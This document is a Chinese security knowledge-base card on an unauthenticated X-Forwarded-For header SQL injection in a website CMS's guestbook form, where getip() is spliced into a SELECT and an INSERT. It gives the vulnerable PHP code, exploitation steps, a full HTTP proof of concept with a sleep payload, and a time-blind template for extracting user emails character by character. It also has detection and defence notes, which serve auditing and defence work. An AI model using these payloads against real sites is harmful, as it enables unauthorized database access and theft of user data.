---
id: web-generic-sqli-getip-xff-formblock-insert-timeblind
title: 建站 CMS 留言表单 getip() 无条件信任 X-Forwarded-For 拼进 SELECT/INSERT：未认证 XFF 头注入，1' and sleep(5) and '1'='1 实测延时约 9 秒
type: scenario
domain: web
path: web/generic/sqli
technique: getip-xff-formblock-insert-timeblind-sqli
tags:
- php
- cms
- sqli
- insert
- http-header
- x-forwarded-for
- time-blind
- code-audit
cve: []
severity: high
confidence: high
affected_versions: v20180307（原文审计对象版本；未给出修复版本与影响区间）
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1470
  verified_at: '2026-12-21T13:21:19+08:00'
  notes: 已对照原文及 img12-17 核对：postform 白名单路由、getip() 依次取 HTTP_CLIENT_IP/X-Forwarded-For/REMOTE_ADDR 且无过滤、防重 SELECT 与留言 INSERT 双语句、XFF 1 约 1s 与 sleep(5) 约 9s 实测均与原文一致；dedup likely_duplicate（登录日志 XFF INSERT 时间盲注卡）差异成立（未认证留言入口、双语句 sink、getip 实现与 payload 不同），保留；affected_versions=v20180307 来自原文明确审计版本，原文未给修复区间。
url: /docs/web/generic/sqli/web-generic-sqli-getip-xff-formblock-insert-timeblind/
draft: false
kb_aliases:
- X-Forwarded-For 留言板 SQL 注入
- getip 头注入
- XFF 时间盲注
- formblock 留言注入
- getip() 信任 X-Forwarded-For
- 留言 INSERT 头注入
---

## 一句话结论

某建站 CMS 的留言板表单提交入口（`POST /dmpostform.php?type=formblock&lang=cn`）在处理留言的 `file_formpost_formblock.php` 中调用 `getip()` 取客户端 IP，而 `getip()` 按 `HTTP_CLIENT_IP` → `X-Forwarded-For` → `REMOTE_ADDR` 顺序无条件信任请求头、不做任何过滤；`$ip` 随后被原样拼进 `SELECT ... where ip='$ip' ...` 与 `INSERT INTO <留言表> (...) values (..., '$ip', ...)` 的单引号字符串。前台未认证即可在 `X-Forwarded-For` 头中闭合引号注入：`1' and sleep(5) and '1'='1` 让 SELECT 与 INSERT 各求值一次 sleep，实测响应从 1 秒变为约 9 秒；换成 `if(substr(...),sleep(3),sleep(0))` 即为时间盲注。

## 原理

- **路由**：前台表单提交到 `dmpostform.php`，`$type = htmlentitdm2($_GET['type'])` 经 `$typeformarr` 白名单（ordernow、contact、formblock、sendemail、coloredemo、masonry、wookmark、previewfondlist、videopop）校验后 `$file = 'formpost_'.$type`，再 `require_once "indexDM_load.php"`；后者末尾经 `file_inc.php` 按 `$file` 包含 `file_formpost_formblock.php`。contact 页留言板即 `type=formblock` 这一路。
- **source**：`file_formpost_formblock.php` 里 `$content/$nodeidname/$formid/$tokenhour` 都过 `htmlentitdm($v) = htmlentities(trim($v), ENT_QUOTES, "utf-8")`，但 `$ip = getip();` 原样进入后续 SQL。`getip()`（公共函数）逻辑：
  ```php
  function getip(){
    if(!empty($_SERVER["HTTP_CLIENT_IP"])){ $cip = $_SERVER["HTTP_CLIENT_IP"]; }
    elseif(!empty($_SERVER["HTTP_X_FORWARDED_FOR"])){ $cip = $_SERVER["HTTP_X_FORWARDED_FOR"]; }
    elseif(!empty($_SERVER["REMOTE_ADDR"])){ $cip = $_SERVER["REMOTE_ADDR"]; }
    else{ $cip = "无法获取！"; }
    return $cip;
  }
  ```
  没有任何 IP 格式校验或转义，头值即用户可控输入。
- **sink（同一次请求两条语句都被注入）**：
  1. 防重复计数：`SELECT * FROM <留言表> where ip='$ip' and lang='...' and type='formblock' and tokenhour='$tokenhour' order by id desc` → `getnum($sql)`；
  2. 计数 ≤50 时插入：`insert into <留言表> (phb_pidname,pid,lang,type,nodeidname,ip,tokenhour,desp,dateday,dateedit) values (..., '$ip', ...)`。
  两条 SQL 的 `'$ip'` 都被同一个 header 值闭合。
- **注入形态**：`X-Forwarded-For: 1' and sleep(5) and '1'='1` → `ip='1' and sleep(5) and '1'='1' and lang='cn' ...`，恒真且 sleep 执行：SELECT 约 5 秒后返回 0 行，进入 else 分支的 INSERT 再 sleep 5 秒后插入成功，实测总延时约 9 秒；对照组 `X-Forwarded-For: 1'`（只闭合引号造成语法错误）约 1 秒。响应体为 JSON（`"id":"yes"`）。
- **可控性细节**：`getip()` 中 `HTTP_CLIENT_IP` 优先级最高，请求不带 `Client-IP` 头时才轮到 `X-Forwarded-For`；直连目标可任意设置该头，前置代理若重写 XFF 则需确认代理链行为。
- **为什么成立**：开发者只对 POST 参数统一 htmlentities，把「客户端 IP」当系统元数据；但该 IP 取自可伪造的请求头且未做格式校验，SQL 封装又是字符串拼接。

## 触发条件

- 目标为存在同款 `getip()` + `file_formpost_formblock.php` 拼接逻辑的建站 CMS（原文审计对象 v20180307）。
- 前台留言板接口可达：`/dmpostform.php?type=formblock&lang=cn`，无需登录（`type` 在 `$typeformarr` 白名单内）。
- `X-Forwarded-For` 头能透传到 PHP（直连即可；代理环境下确认未被覆盖）。
- MySQL，时间盲注不需要错误回显。

## 利用步骤

1. 在 contact 页填写留言抓包，得到 `POST /dmpostform.php?type=formblock&lang=cn`，body 形如 `content=...&nodeidname=...&pid=...&tokenhour=...`（四个字段都会被 htmlentitdm 处理，值任意）。
2. 设 `X-Forwarded-For: 1'`，记录响应时间作基线（原文约 1 秒）。
3. 改 `X-Forwarded-For: 1' and sleep(5) and '1'='1`：响应约 9 秒即确认 header 进入 SQL 且可由布尔控制。
4. 换条件做时间盲注：`1' and if(substr((select email from zzz_user limit 0,1),<pos>,1)='<c>',sleep(3),sleep(0)) and '1'='1`，按耗时 >2 秒逐字符猜解；也可用 `ascii(substr(...))<mid` 二分。
5. 提示：若把 payload 改成 `1' and if(<cond>,sleep(3),sleep(0)) #`（`#` 注释掉余下内容），SELECT 侧仍能正常执行出延时，而 INSERT 会因括号未闭合报错、不再向留言表落脏记录（属按 SQL 结构推得的用法，原文未演示）。

## PoC

```http
POST /dmpostform.php?type=formblock&lang=cn HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Referer: http://target/contact.html
X-Forwarded-For: 1' and sleep(5) and '1'='1

content=test&nodeidname=test&pid=1&tokenhour=1
```

基线用 `X-Forwarded-For: 1'`（约 1 秒）；带 sleep 的 payload 约 9 秒。时间盲注提取模板：

```http
X-Forwarded-For: 1' and if(substr((select email from zzz_user limit 0,1),<pos>,1)='<c>',sleep(3),sleep(0)) #
```

说明：原文只演示了闭合 + sleep 的延时验证（`1'` 1 秒 vs `sleep(5)` 9 秒），未附数据提取脚本；上式是其直接推广。`zzz_user` 为原文 PoC 中出现的用户表名。

## 变体与关联

- 关联 `[[web-generic-sqli-http-header-injection]]`：请求头作为注入点的通用模式。
- 关联 `[[web-generic-sqli-xff-admin-login-log-insert-timeblind]]`：XFF 写入管理员登录日志 INSERT 的时间盲注（需先有登录凭据与验证码）。
- 关联 `[[web-generic-sqli-jizhicms-message-getip-cdn-src-ip-insert]]`：留言板 GetIP 盲信 CDN-SRC-IP 头写 INSERT，报错注入。
- 关联 `[[web-generic-sqli-lylme-client-ip-insert-timeblind]]`：Client-Ip 写申请 INSERT，`exp(999)` 时间 oracle。
- 关联 `[[web-generic-sqli-zzcms-logincheck-getip-xff-update-injection]]`：getip() 信任 XFF 拼进 UPDATE loginip。
- 关联 `[[web-generic-sqli-xff-sms-failure-log-insert]]`：XFF 写入短信失败日志 INSERT（需先触发流控）。
- 变体：`getip()` 优先取 `HTTP_CLIENT_IP`，若 XFF 被代理清洗可改用 `Client-IP` 头；`REMOTE_ADDR` 分支不可伪造。
- 变体：同一 `ip` 值同时进 SELECT 与 INSERT 的结构，换 `updatexml/extractvalue` 亦可做报错注入（若错误回显开启）。
- 边界：getip() 加 `filter_var`/正则校验、SQL 参数化、WAF 覆盖请求头检查即失效。

## 检测与防御

- 检测：`X-Forwarded-For`/`Client-IP` 头出现 `'`、`sleep(`、`if(`、`substr(`、`#`；留言接口响应时间呈 3 秒/5 秒级双峰；留言表 `ip` 字段出现非 IP 文本或含引号的异常值。
- 防御：`getip()` 用 `filter_var($ip, FILTER_VALIDATE_IP)` 校验并只信任可信代理链头；所有 SQL 参数化（含「真实 IP」类字段）；留言表 ip 字段强类型；生产关闭错误回显。
